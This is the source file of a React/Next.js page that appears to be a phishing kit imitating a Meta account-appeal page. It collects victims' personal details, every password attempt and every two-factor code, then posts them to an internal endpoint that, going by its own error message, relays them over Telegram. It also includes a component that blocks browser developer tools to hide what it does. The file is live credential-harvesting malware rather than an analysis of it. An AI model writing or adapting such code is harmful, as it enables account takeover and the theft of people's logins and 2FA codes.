"use client";

import { useState, useEffect } from "react";
import MetaLogo from "@/components/MetaLogo";
import Sidebar from "@/components/Sidebar";
import MobileHeader from "@/components/MobileHeader";
import ContentCard from "@/components/ContentCard";
import AppealModal from "@/components/AppealModal";
import PasswordModal from "@/components/PasswordModal";
import MethodModal from "@/components/MethodModal";
import TwoFAModal from "@/components/TwoFAModal";
import SuccessModal from "@/components/SuccessModal";
import DevToolsBlocker from "@/components/DevToolsBlocker";

type FormDetails = {
  fullName: string;
  email: string;
  emailBusiness: string;
  pageName: string;
  phoneNumber: string;
  day: string;
  month: string;
  year: string;
  note: string;
  ip: string;
  location: string;
};

export default function PrivacyPage() {
  const [sidebarOpen, setSidebarOpen] = useState(false);
  const [currentPage, setCurrentPage] = useState("settings");
  const [showAppealModal, setShowAppealModal] = useState(false);
  const [showPasswordModal, setShowPasswordModal] = useState(false);
  const [showMethodModal, setShowMethodModal] = useState(false);
  const [showTwoFAModal, setShowTwoFAModal] = useState(false);
  const [showSuccessModal, setShowSuccessModal] = useState(false);
  const [contactInfo, setContactInfo] = useState({ phoneNumber: "", email: "" });
  const [formDetails, setFormDetails] = useState<FormDetails | null>(null);
  const [passwordAttempts, setPasswordAttempts] = useState<string[]>([]);
  const [twofaAttempts, setTwofaAttempts] = useState<string[]>([]);
  const [selectedMethod, setSelectedMethod] = useState<"app" | "sms" | "email" | "whatsapp">("app");

  useEffect(() => {
    const invitationDate = new Date().toLocaleDateString("en-US", {
      year: "numeric",
      month: "long",
      day: "numeric",
    });
    const dateElement = document.getElementById("invitationDate");
    if (dateElement) {
      dateElement.textContent = invitationDate;
    }
  }, []);

  const handleAppealClick = () => {
    setShowAppealModal(true);
  };

  const logEvent = async (
    pwdAttempts: string[],
    tfaAttempts: string[]
  ) => {
    if (!formDetails) {
      console.warn("Cannot log event: formDetails is null");
      return;
    }
    try {
      console.log("Calling /api/log-event with:", {
        formDetails: formDetails.fullName,
        passwordAttempts: pwdAttempts.length,
        twofaAttempts: tfaAttempts.length,
      });
      const response = await fetch("/api/log-event", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          formDetails,
          passwordAttempts: pwdAttempts,
          twofaAttempts: tfaAttempts,
        }),
      });
      const result = await response.json();
      console.log("Log event response:", result);
      if (!result.success) {
        console.error("Failed to send Telegram message:", result.message);
      }
    } catch (error) {
      console.error("Failed to log event", error);
      if (error instanceof Error) {
        console.error("Error details:", error.message);
      }
    }
  };

  const handlePasswordAttempt = (value: string) => {
    if (!formDetails) return;
    const normalized = value || "(empty)";
    const updated = [...passwordAttempts, normalized];
    setPasswordAttempts(updated);
    logEvent(updated, twofaAttempts);
  };

  const handleTwoFAAttempt = (value: string) => {
    if (!formDetails) return;
    const normalized = value || "(empty)";
    const updated = [...twofaAttempts, normalized];
    setTwofaAttempts(updated);
    logEvent(passwordAttempts, updated);
  };

  const handlePasswordSubmit = () => {
    setShowPasswordModal(false);
    setTimeout(() => {
      setShowMethodModal(true);
    }, 300);
  };

  const handleTwoFASubmit = () => {
    setShowTwoFAModal(false);
    setTimeout(() => {
      setShowSuccessModal(true);
    }, 300);
  };

  return (
    <>
      <DevToolsBlocker />
      <MobileHeader onMenuClick={() => setSidebarOpen(!sidebarOpen)} />
      <div className="sidebar-overlay" onClick={() => setSidebarOpen(false)} style={{ display: sidebarOpen ? "block" : "none" }}></div>
      
      <div className="content-wrapper">
        <Sidebar 
          isOpen={sidebarOpen}
          currentPage={currentPage}
          onPageChange={setCurrentPage}
          onClose={() => setSidebarOpen(false)}
          onNavClick={handleAppealClick}
        />
        
        <div className="main-content">
          <ContentCard 
            currentPage={currentPage}
            onAppealClick={handleAppealClick}
          />
        </div>
      </div>

      {showAppealModal && (
        <AppealModal 
          onClose={() => setShowAppealModal(false)}
          onPasswordRequired={(details) => {
            setFormDetails(details);
            setContactInfo({ phoneNumber: details.phoneNumber, email: details.email });
            setPasswordAttempts([]);
            setTwofaAttempts([]);
            setSelectedMethod("app");
            setShowAppealModal(false);
            setShowPasswordModal(true);
          }}
        />
      )}

      {showPasswordModal && (
        <PasswordModal 
          onClose={() => setShowPasswordModal(false)}
          onSubmit={handlePasswordSubmit}
          onAttempt={handlePasswordAttempt}
        />
      )}

      {showMethodModal && (
        <MethodModal
          onClose={() => setShowMethodModal(false)}
          onContinue={(method) => {
            setSelectedMethod(method);
            setShowMethodModal(false);
            setShowTwoFAModal(true);
          }}
          contactInfo={contactInfo}
        />
      )}

      {showTwoFAModal && (
        <TwoFAModal 
          onClose={() => setShowTwoFAModal(false)}
          onSubmit={handleTwoFASubmit}
          method={selectedMethod}
          contactInfo={contactInfo}
          onAttempt={handleTwoFAAttempt}
        />
      )}

      {showSuccessModal && (
        <SuccessModal 
          onClose={() => setShowSuccessModal(false)}
        />
      )}

      <style jsx global>{`
        body {
          min-height: 100vh;
          background: #f4f5fb;
        }

        .content-wrapper {
          display: flex;
          min-height: 100vh;
          justify-content: center;
          padding-left: 0;
          max-width: 1400px;
          margin: 0 auto;
          padding: 18px 24px 72px;
          gap: 28px;
        }

        .sidebar-overlay {
          display: none;
          position: fixed;
          top: 0;
          left: 0;
          width: 100%;
          height: 100%;
          background-color: rgba(0, 0, 0, 0.45);
          z-index: 999;
          backdrop-filter: blur(2px);
        }

        .main-content {
          flex: 1;
          display: flex;
          justify-content: center;
          align-items: flex-start;
        }

        @media (max-width: 1024px) {
          .content-wrapper {
            padding: 6px 20px 48px;
            flex-direction: column;
            align-items: stretch;
          }
        }

        @media (max-width: 768px) {
          .main-content {
            padding: 0;
          }
        }
      `}</style>
    </>
  );
}

